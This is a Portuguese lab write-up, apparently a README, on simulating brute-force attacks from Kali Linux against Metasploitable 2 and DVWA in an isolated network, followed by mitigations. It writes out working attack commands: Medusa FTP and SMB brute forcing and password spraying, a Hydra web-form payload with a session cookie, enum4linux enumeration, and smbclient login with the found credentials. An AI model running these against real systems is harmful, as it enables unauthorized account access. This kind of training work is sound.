# Lab: Simulação de Ataques de Força Bruta com Kali Linux

## 1. Introdução

Este laboratório documenta a simulação de ataques de força bruta em ambiente controlado, utilizando:

* Kali Linux (Versão 2025.4)
* Metasploitable 2
* Medusa e Hydra
* Damn Vulnerable Web Application (Versão 1.0.7)

![Captura do Lab](images/lab.png "Máquinas Virtual Box")

O objetivo foi compreender, executar e documentar técnicas de:

* Brute force em FTP
* Automação de tentativas Login em formulário web
* Enumeração de usuários SMB
* Password spraying
* Medidas práticas de mitigação

Todos os testes foram realizados em laboratório isolado, sem impacto a terceiros, com rede no modo `host-only`

---

## 2. Ambiente de Laboratório

### 2.1 Infraestrutura

* Hypervisor: VirtualBox
* Rede: Host-Only
* Comunicação restrita entre as máquinas virtuais

| Máquina          | Função           |
| ---------------- | ---------------- |
| Kali Linux       | Máquina atacante |
| Metasploitable 2 | Máquina alvo     |

---

## 3. Reconhecimento

![ip metasploitable](images/ms_ip.png "Capturando ip da máquina alvo")

Após identificar o endereço IP da máquina alvo, foi realizado scan de portas e serviços:

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.103
```

### Serviços identificados

* FTP (21)
* SSH (22)
* HTTP (80)
* SMB (139, 445)

![nmap scan](images/nmap_scan.png "Descobrindo serviços")

---

## 4. Ataque 1 — Força Bruta em FTP

### 4.1 Objetivo

Testar credenciais fracas no serviço FTP exposto.

### 4.2 Wordlists Utilizadas

Lista de usuários:
[users.txt](scripts/users.txt)

Lista de senhas:
[passwords.txt](scripts/passwords.txt)

### 4.3 Execução

```bash
medusa -h 192.168.56.103 -U users.txt -P passwords.txt -M ftp
```

![medusa ftp](images/medusa_ftp.png "Brute force em FTP")

### 4.4 Resultado

Foi identificada credencial válida utilizando senha capturada no Medusa.
Acesso confirmado manualmente via:

```bash
ftp 192.168.56.103
```

![ftp login](images/ftp_login.png "Login manualmente em FTP")

### 4.5 Análise

A vulnerabilidade não está no protocolo em si, mas na ausência de política de senha forte e controle de tentativas.

---

## 5. Ataque 2 — Força Bruta em Formulário Web (DVWA)

Alvo:

```html
http://192.168.56.103/dvwa/vulnerabilities/brute/
```

![Bruteforce login](images/bruteforce_login.png "Página de Login Bruteforce")

### 5.1 Estratégia

* Identificar Requisição após formulário: Descoberto método GET
* Identificação de parâmetros: Parâmetros "username" e "password" sem token no body
* Identificado Cookie de Sessão
* Identificado Resposta "Login Failed".
* Automatização com Hydra

![Bruteforce login](images/bruteforce_login_request.png "Detalhes Request")
![Bruteforce Cokkies Detalhes](images/bruteforce_cookies.png "Detalhes Cookies")

Agora precisamos capturar a mensagem de erro para montar o payload:

![Mensagem erro Login](images/bruteforce_hydra_failed_message.png "Detalhes Erro Login")

### 5.2 Execução

Com o cookie da sessão, e também a mensagem de erro agora montamos o payload para o Hydra.

Payload:

```bash
hydra -L wordlists/users.txt -P wordlists/passwords.txt 192.168.56.103 \
http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:h=Cookie\: PHPSESSID=e90302db65232a0a771c49c8581147b2; security=low:F=Username and/or password incorrect."
```

![Execução Payload Hydra](images/bruteforce_hydra.png "Sucesso Autenticação Hydra")

### 5.3 Resultado

Credenciais fracas foram aceitas com múltiplas tentativas, sem:

* Bloqueio de conta
* Rate limiting
* CAPTCHA
* MFA

### 5.4 Mitigações

* Implementação de bloqueio após tentativas falhas
* CAPTCHA
* Autenticação multifator
* Tokens CSRF
* Monitoramento de logs

---

## 6. Ataque 3 — Enumeração SMB e Password Spraying

### 6.1 Enumeração usuários SMB

```bash
enum4linux -a 192.168.56.103 > smb_scan_result.txt
```

![Execução Enum4linux](images/enum_smb_result.png "Resultado Enumeração Usuários")

Encontramos alguns usuários que devemos nos preocupar:

* msfadmin
* user
* postgres

Salvamos então em `smb_users.txt`

---

### 6.2 Password Spraying

Execução utilizando uma senha comum para múltiplos usuários:

Vamos utilizar como senha `msfadmin` e lista de usuários `users.txt`

```bash
medusa -h 192.168.56.103 -U smb_users.txt -P passwords.txt -M smbnt -t 3 -T 5
```

![Ataque SMB Password spraying](images/smb_atack_result.png "Resultado SMB Ataque")

### 6.3 Validação Manual

Com nosso usuário e senha em mãos:

msfadmin:msfadmin

Vamos tentar conectar e listar os diretórios:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

![Acesso Concedido SMB](images/smb_directories_success.png "Listagem diretórios SMB")

### 6.4 Análise

O ataque demonstrou que:

* Diretório `tmp` exposto que facilita a execução de malwares ou reverse shell
* Senhas previsíveis em compartilhamento de arquivos
* Password spraying é dificilmente detectado
* Serviços internos mal configurados representam alto risco

---

## 7. Avaliação de Risco

| Serviço | Vulnerabilidade                    | Impacto                  |
| ------- | ---------------------------------- | ------------------------ |
| FTP     | Senha fraca e previsivel           | Acesso não autorizado    |
| Web     | Ausência de controle de tentativas | Comprometimento de conta |
| SMB     | Senhas previsíveis                 | Movimento lateral        |

---

## 8. Recomendações de Segurança

1. Autenticação Multi-fator
2. Senhas fortes, e que expiram de tempo em tempo
3. Bloqueio de IPs após múltiplas tentativas de login
4. Monitoramento inteligente de logs de comportamento (IDS/ IPS): de acordo com o comportamento do sistema alguns algoritmos já conseguem prever comportamento.
5. Segmentação da rede, serviços internos não devem ser expostos
6. Auditorias  regulares com ferramentas do Kali Linux como testes de Penetração (PENTEST)

---

## 9. Conclusão

Não é necessário ter muitos conhecimentos técnicos, quando as senhas de acesso são prevísiveis.

A Segurança falha quando o serviços internos são negligenciados e expostos para internet.

O serviço SMB, somente deveria estar disponivel para redes internas.

Os usuários continuam usando senhas fracas e prevísiveis.

As organizações precisam aplicar controles de segurança de nivel estrutural até comportamental:

* políticas de senhas fortes
* autenticação multifator
* essencial em investir em monitoramento inteligente
* Sistemas de detecção de comportamento anômolo para segmentar redes
* Auditorias regulares com ferramentas de ataques como  OpenVaas
* A força e qualidade da segurança não depende só de firewall, mas de detalhes como identificar, explorar e corrigir.

Nenhuma vulnerabilidade crítica foi explorada além do uso de credenciais fracas.
O fator humano permanece como principal vetor de risco.

---

## 10. Estrutura do Repositório

```txt
/images
/wordlists
README.md
```
